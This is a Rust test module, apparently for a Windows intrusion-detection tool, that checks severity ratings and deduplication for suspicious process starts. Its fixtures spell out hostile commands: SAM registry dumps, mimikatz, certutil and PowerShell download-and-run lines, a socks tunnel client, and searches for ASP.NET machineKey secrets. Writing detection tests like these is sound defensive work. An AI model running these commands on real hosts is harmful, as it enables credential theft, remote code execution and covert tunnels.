                wrote(50, 2500, cmd, "cmd /c whoami", W3WP, 1),
                wrote(51, 50, who, "whoami", cmd, 1),
            ],
        );
        assert_eq!(names(&ended[1]), ["cmd.exe", "w3wp.exe"]);
        // The number of the parent belongs to somebody else by now.
        let mut other = [proc(60, 1, r"C:\x\other.exe", "", NOON + 9000)];
        assert_eq!(
            names(&sorted(&mut w, &mut other, &[wrote(61, 60, who, "whoami", cmd, 2)])[0]),
            ["cmd.exe"]
        );
        assert!(
            sorted(&mut w, &mut other, &[wrote(62, 60, who, "whoami", "", 3)])[0]
                .ancestors
                .is_empty()
        );
        // Any number of them.
        for i in 0..10_000u32 {
            sorted(
                &mut w,
                &mut [],
                &[wrote(1000 + 4 * i, 9, who, "whoami", "", 4)],
            );
        }
        assert!(w.recent.len() <= 4096);
    }

    #[test]
    fn whoever_finds_it_says_where_it_is_from() {
        let (mut w, x) = (windows(), r"C:\x\relay.exe");
        let line = "relay client 192.0.2.7:80 R:socks";
        let ended = sorted(&mut w, &mut [], &[wrote(50, 7, x, line, "", 1)]);
        let of = |pid| {
            procs::base(
                "proc.tunnel",
                Severity::High,
                "x".into(),
                &proc(pid, 7, x, line, 1),
            )
        };
        let mut found = [of(50), of(51)];
        say_where_from(&mut found, &ended);
        assert!(found[0].evidence["seen_in"].contains("4688"));
        assert!(found[0].detail.contains("Windows' own record"));
        assert!(!found[1].evidence.contains_key("seen_in") && found[1].detail.is_empty());
    }

    #[test]
    fn what_has_ended_is_high_at_most() {
        let cfg = extended();
        let mut memory = extended::Memory::default();
        let mut w = windows();
        let cmd = r"C:\Windows\System32\cmd.exe";
        let mut all = vec![proc(2500, 700, W3WP, "", NOON - 9000)];
        assert!(w
            .judge_asking(&|_| true, &cfg, &mut memory, &[], &all)
            .is_empty());
        let shell = [wrote(70, 2500, cmd, "cmd /c dir", W3WP, 1)];
        let ended = sorted(&mut w, &mut all, &shell);
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &ended, &all);
        assert_eq!(rules(&f), [("proc.service_shell", Severity::High)]);
        assert!(f[0].evidence["seen_in"].contains("4688"));
        // (An operator who tries a web server on their own desktop.)
        let f = w.judge_asking(&|_| false, &cfg, &mut memory, &ended, &all);
        assert_eq!(rules(&f), [("proc.service_shell", Severity::Medium)]);
        assert!(f[0].detail.contains("so this is rated medium"));
        // The same found running is critical, as ever.
        let by_list = procs::evaluate(&ended[0].p, &[&all[0]], &cfg);
        assert_eq!(
            rules(&by_list),
            [("proc.service_shell", Severity::Critical)]
        );
        // An operator who wants it critical has it.
        let set = Config::parse("[rules.\"proc.service_shell\"]\nseverity = \"critical\"").unwrap();
        assert_eq!(
            super::super::apply_rule_overrides(&set, f)[0].severity,
            Severity::Critical
        );
        // The same again is told once; another command is another.
        let key = |w: &mut Windows, pid, cmdline: &str, memory: &mut extended::Memory| {
            let ended = sorted(
                w,
                &mut [all[0].clone()],
                &[wrote(pid, 2500, cmd, cmdline, W3WP, 2)],
            );
            w.judge_asking(&|_| true, &cfg, memory, &ended, &all)[0]
                .key
                .clone()
        };
        let first = key(&mut w, 71, "cmd /c dir 1", &mut memory);
        assert!(first.starts_with("proc.service_shell|same|"));
        assert_eq!(first, key(&mut w, 72, "cmd /c dir 2", &mut memory));
        assert_ne!(first, key(&mut w, 73, "cmd /c type x", &mut memory));
        // Installers run from temp folders.
        let tmp = [wrote(
            74,
            700,
            r"C:\Windows\Temp\x\DismHost.exe",
            "DismHost.exe",
            "",
            2,
        )];
        let ended = sorted(&mut w, &mut [], &tmp);
        assert!(w
            .judge_asking(&|_| true, &cfg, &mut memory, &ended, &all)
            .is_empty());
        let tool = [wrote(75, 700, r"C:\x\mimikatz.exe", "mimikatz", "", 2)];
        let ended = sorted(&mut w, &mut [], &tool);
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &ended, &all);
        assert_eq!(rules(&f), [("proc.attack_tool", Severity::High)]);
    }

    fn by_service(exe: &str, cmdline: &str, service: &str, of_system: bool) -> Option<Finding> {
        let s = proc(2500, 700, service, "", 1);
        starts::service_program(
            &proc(80, 2500, exe, cmdline, 2),
            &s,
            &extended(),
            WINDIR,
            &|_| of_system,
        )
    }

    #[test]
    fn what_a_service_has_no_use_for() {
        let sys = |f: &str| format!(r"C:\Windows\System32\{}", f);
        for (exe, cmdline) in [
            (sys("whoami.exe"), "whoami"),
            (sys("HOSTNAME.EXE"), "hostname"),
            (sys("net.exe"), "net user /domain"),
            (sys("findstr.exe"), r"findstr /si machineKey C:\inetpub\*"),
            (sys("reg.exe"), r"reg query HKU\S-1-5-20\Software\Microsoft\ASP.NET\4.0.30319.0 /v AutoGenKeysV4"),
            (sys("inetsrv\\appcmd.exe"), "appcmd list config /section:system.web/machineKey"),
            (r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\aspnet_regiis.exe".into(), "aspnet_regiis -pdf x y"),
            (r"C:\Windows\Temp\gp.exe".into(), "gp.exe -cmd whoami"),
            (r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\x\csc.exe".into(), "csc.exe"),
        ] {
            let f = by_service(&exe, cmdline, W3WP, true).expect(cmdline);
            assert_eq!(f.severity, Severity::High, "{}", cmdline);
            assert!(f.key.starts_with("proc.service_program|same|"));
            // Anybody can start a program and call it nginx.
            let f = by_service(&exe, cmdline, W3WP, false).unwrap();
            assert_eq!(f.severity, Severity::Medium);
            assert!(f.detail.contains("rated medium"));
        }
        for exe in [
            r"C:\php\php-cgi.exe",
            r"C:\inetpub\x\w.exe",
            r"D:\Windows\System32\conhost.exe",
        ] {
            assert_eq!(
                by_service(exe, "x", W3WP, true).unwrap().severity,
                Severity::Medium,
                "{}",
                exe
            );
        }
        assert!(by_service(&sys("net.exe"), "", W3WP, true)
            .unwrap()
            .detail
            .contains("could not be read"));
        let sql = r"C:\Program Files\SQL\sqlservr.exe";
        for (exe, cmdline, service) in [
            (
                r"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe",
                "csc /noconfig",
                W3WP,
            ),
            (
                r"C:\Windows\Microsoft.NET\Framework\v2.0.50727\vbc.exe",
                "vbc",
                W3WP,
            ),
            (r"C:\WINDOWS\system32\conhost.exe", "conhost 0x4", W3WP),
            (
                r"C:\Windows\SysWOW64\WerFault.exe",
                "WerFault -u -p 1",
                W3WP,
            ),
            (r"C:\Windows\System32\cmd.exe", "cmd /c x", W3WP),
            (W3WP, "w3wp", W3WP),
            (r"C:\Program Files\SQL\fdlauncher.exe", "x", sql),
            (
                r"C:\Windows\System32\whoami.exe",
                "whoami",
                r"C:\Windows\explorer.exe",
            ),
        ] {
            assert!(
                by_service(exe, cmdline, service, true).is_none(),
                "{} {}",
                exe,
                service
            );
        }
    }

    #[test]
    fn a_service_is_learned_first_and_told_once() {
        let cfg = extended();
        let mut memory: extended::Memory = serde_json::from_str(r#"{"learned":true}"#).unwrap();
        let mut w = windows();
        let iis = proc(2500, 700, W3WP, "", 1000);
        let php = proc(90, 2500, r"C:\php\php-cgi.exe", "php-cgi", 2000);
        let mut all = vec![iis, php.clone()];
        // It ran before the update that brought these rules.
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &[], &all);
        assert!(told(&cfg, &mut memory, f).is_empty());
        all.push(ProcInfo {
            pid: 91,
            start: 3000,
            ..php
        });
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &[], &all);
        assert!(told(&cfg, &mut memory, f).is_empty(), "known");
        let new = |pid, version| {
            proc(
                pid,
                2500,
                &format!(r"C:\im-7.1.{}\convert.exe", version),
                "convert a b",
                4000,
            )
        };
        all.push(new(92, 1));
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &[], &all);
        assert_eq!(
            rules(&told(&cfg, &mut memory, f)),
            [(starts::SERVICE_RULE, Severity::Medium)]
        );
        // Kept over a restart, and good for the next version too.
        let text = serde_json::to_string(&memory).unwrap();
        let mut memory: extended::Memory = serde_json::from_str(&text).unwrap();
        let mut w = windows();
        all.push(new(93, 12));
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &[], &all);
        assert_eq!(f.len(), 4, "a restart looks at all");
        assert!(told(&cfg, &mut memory, f).is_empty());
        // A new baseline learns again.
        memory.start_over();
        let f = windows().judge_asking(&|_| true, &cfg, &mut memory, &[], &all);
        assert!(told(&cfg, &mut memory, f).is_empty());
    }

    #[test]
    fn copies_of_passwords_are_high_with_the_rights_for_it() {
        let cfg = extended();
        let host = Host {
            root: WINDIR,
            lsass: Some(624),
            of_system: &|_| true,
        };
        let reg = |n: u32| {
            proc(
                95,
                1,
                r"C:\Windows\System32\reg.exe",
                &format!(r"reg save hklm\sam D:\b\sam-2026123{}", n),
                5,
            )
        };
        let shell = proc(
            1,
            0,
            r"C:\Windows\System32\cmd.exe",
            r"cmd /c reg save hklm\sam D:\b\x",
            1,
        );
        let judge =
            |p: &ProcInfo, above: &[&ProcInfo], admin| host.judge(p, above, &cfg, &|| admin);
        let f = judge(&reg(0), &[], Some(true));
        assert_eq!(rules(&f), [(starts::DUMP_RULE, Severity::High)]);
        assert_eq!(f[0].evidence["what"], "the local accounts (SAM)");
        assert_eq!(
            f[0].key,
            judge(&reg(1), &[], Some(true))[0].key,
            "every night"
        );
        // Whoever has no rights gets nothing by it: nor a host off the net.
        for admin in [Some(false), None] {
            let f = judge(&reg(0), &[], admin);
            assert_eq!(rules(&f), [(starts::DUMP_RULE, Severity::Medium)]);
        }
        assert_eq!(judge(&shell, &[], Some(true)).len(), 1);
        assert!(
            judge(&reg(0), &[&shell], Some(true)).is_empty(),
            "one report"
        );
        let mut allow = extended();
        allow.allow.process_names = vec!["reg".into()];
        assert!(host.judge(&reg(0), &[], &allow, &|| Some(true)).is_empty());
        // Nothing of the first pass is high.
        let ended = |w: &mut Windows| {
            let dump = wrote(
                96,
                1,
                r"C:\Windows\System32\reg.exe",
                r"reg save hklm\sam x",
                "",
                1,
            );
            sorted(w, &mut [], &[dump])
        };
        let (mut w, mut memory) = (windows(), extended::Memory::default());
        for severity in [Severity::Medium, Severity::High] {
            let ended = ended(&mut w);
            let f = w.judge_asking(&|_| true, &cfg, &mut memory, &ended, &[]);
            assert_eq!(rules(&f), [(starts::DUMP_RULE, severity)]);
        }
    }

    #[test]
    fn a_saved_script_is_medium_and_told_once() {
        let cfg = extended();
        let host = Host {
            root: WINDIR,
            lsass: None,
            of_system: &|_| true,
        };
        let curl = |file: &str| {
            let c = format!(r"curl -o C:\Users\Public\{} https://example.com/x", file);
            host.judge(
                &proc(97, 1, r"C:\Windows\System32\curl.exe", &c, 5),
                &[],
                &cfg,
                &|| None,
            )
        };
        assert_eq!(rules(&curl("a.exe")), [("proc.lolbin", Severity::Medium)]);
        assert_eq!(curl("a.exe")[0].key, curl("b.exe")[0].key);
        let c = "powershell iex (iwr https://example.com/a.ps1 -OutFile a.ps1)";
        assert!(
            host.judge(&proc(98, 1, "powershell.exe", c, 5), &[], &cfg, &|| None)
                .is_empty(),
            "is told as worse"
        );
    }

    #[test]
    fn one_start_is_one_finding() {
        let p = proc(
            99,
            2500,
            r"C:\Windows\System32\certutil.exe",
            "certutil -urlcache -f http://203.0.113.5/a a",
            5,
        );
        let mut found = procs::evaluate(&p, &[], &extended());
        found.extend(by_service(&p.exe, &p.cmdline, W3WP, true));
        found[1].evidence.insert("pid".into(), "99".into());
        let f = extended::one_per_start(found, true, [(p.pid, p.start)].into_iter());
        assert_eq!(rules(&f), [("proc.lolbin", Severity::High)]);
        assert_eq!(f[0].evidence["also"], starts::SERVICE_RULE);
        assert_eq!(f[0].evidence["service"], "w3wp.exe");
    }

    #[test]
    fn protection_that_goes_away() {
        let (mut w, mut memory) = (windows(), extended::Memory::default());
        let start = Instant::now();
        let at = |secs| start + Duration::from_secs(secs);
        let own = proc(
            5,
            1,
            r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe",
            "",
            1,
        );
        let fake = proc(5, 1, r"C:\Users\bob\MsMpEng.exe", "", 1);
        assert!(w.still_on(&mut memory, &[fake], at(0), 1).is_empty());
        assert!(
            w.still_on(&mut memory, &[], at(500), 1).is_empty(),
            "never ran"
        );
        assert!(w
            .still_on(&mut memory, std::slice::from_ref(&own), at(500), 1)
            .is_empty());
        assert!(
            w.still_on(&mut memory, &[], at(559), 1).is_empty(),
            "an update"
        );
        let f = w.still_on(&mut memory, &[], at(560), 1);
        assert_eq!(rules(&f), [(defender::OFF_RULE, Severity::Medium)]);
        assert_eq!(f[0].key, "defense.tool_off|Microsoft Defender|service");
        assert!(w.still_on(&mut memory, &[], at(900), 1).is_empty(), "once");
        // Another product was installed, and Defender's log said so before.
        let mut other = extended::Memory::default();
        assert!(other.of_windows().0.defender.goes_off("real-time", 1));
        w.still_on(&mut other, std::slice::from_ref(&own), at(1000), 1);
        assert!(w.still_on(&mut other, &[], at(1100), 1).is_empty(), "one");
        // Whether Windows writes down program starts.
        for (records, n) in [
            (None, 0),
            (Some(false), 0),
            (Some(true), 0),
            (Some(false), 1),
            (Some(false), 0),
        ] {
            w.records = records;
            let f = w.still_on(&mut memory, &[], at(901), 1);
            assert_eq!(f.len(), n, "{:?}", records);
        }
    }

    #[test]
    fn check_says_what_windows_records() {
        assert_eq!(recording(Some(true), true).len(), 1);
        assert_eq!(recording(None, false).len(), 1);
        let off = recording(Some(false), false).join("\n");
        assert!(off.contains("auditpol") && off.contains("reg add") && off.contains("passwords"));
        let half = recording(Some(true), false).join("\n");
        assert!(!half.contains("auditpol") && half.contains("reg add"));
        assert_eq!(
            told_by_check(&Config::default(), true),
            Vec::<String>::new()
        );
    }

    #[test]
    fn what_was_learned_without_a_user_is_known_with_one() {
        let cfg = extended();
        let (mut w, mut memory) = (windows(), extended::Memory::default());
        let php = r"C:\php\php-cgi.exe";
        let mut all = vec![
            proc(2500, 700, W3WP, "", NOON - 9000),
            proc(90, 2500, php, "php-cgi", NOON - 8000),
        ];
        assert!(
            w.judge_asking(&|_| true, &cfg, &mut memory, &[], &all)
                .is_empty(),
            "learns"
        );
        let again = [wrote(91, 2500, php, "php-cgi", W3WP, 1)];
        let ended = sorted(&mut w, &mut all, &again);
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &ended, &all);
        assert_eq!(f[0].evidence["user"], r"IIS APPPOOL\shop");
        assert!(told(&cfg, &mut memory, f).is_empty());
    }

    /// Anybody can start a program with the name of a service, and be told as
    /// medium. The service itself is told all the same.
    #[test]
    fn a_service_of_somebody_hides_nothing() {
        let (cfg, mut memory) = (extended(), extended::Memory::default());
        let who = r"C:\Windows\System32\whoami.exe";
        for (service, of_system, severity) in [
            (r"C:\x\w3wp.exe", false, Severity::Medium),
            (W3WP, true, Severity::High),
        ] {
            let f = by_service(who, "whoami", service, of_system).unwrap();
            let f = told(&cfg, &mut memory, vec![f]);
            assert_eq!(rules(&f), [(starts::SERVICE_RULE, severity)]);
        }
    }

    #[test]
    fn a_loop_of_the_same_does_not_hide_the_rest() {
        let cfg = extended();
        let (mut w, mut memory) = (windows(), extended::Memory::default());
        let mut all = vec![proc(2500, 700, W3WP, "", NOON - 9000)];
        w.judge_asking(&|_| true, &cfg, &mut memory, &[], &all);
        let (cmd, reg) = (
            r"C:\Windows\System32\cmd.exe",
            r"C:\Windows\System32\reg.exe",
        );
        let mut events: Vec<Event> = (0..500)
            .map(|i| wrote(3000 + 4 * i, 2500, cmd, "cmd /c x", W3WP, 1))
            .collect();
        events.push(wrote(9000, 700, reg, r"reg save hklm\sam x", "", 2));
        let ended = sorted(&mut w, &mut all, &events);
        let f = w.judge_asking(&|_| true, &cfg, &mut memory, &ended, &all);
        assert_eq!(
            rules(&told(&cfg, &mut memory, f)),
            [
                ("proc.service_shell", Severity::High),
                (starts::DUMP_RULE, Severity::High)
            ]
        );
        // And who started the service is asked once.
        let asked = RefCell::new(0);
        let ask = once_each(|_| {
            *asked.borrow_mut() += 1;
            true
        });
        assert!((0..500).all(|_| ask(&all[0])));
        assert_eq!(*asked.borrow(), 1);
    }

    /// (On Windows. Under Wine there is no Security log to read.)
    #[test]
    fn a_pass_goes_through() {
        let cfg = extended();
        let (mut w, mut memory) = (Windows::new(&cfg), extended::Memory::default());
        for _ in 0..2 {
            let wrote = w.read_starts();
            let mut all = procs::list();
            let ended = w.ended(&mut all, wrote);
            w.judge(&cfg, &mut memory, &ended, &all);
            w.defender(&cfg, &mut memory, &all);
        }
        assert_eq!(w.listed.is_empty(), !cfg!(windows));
    }
}
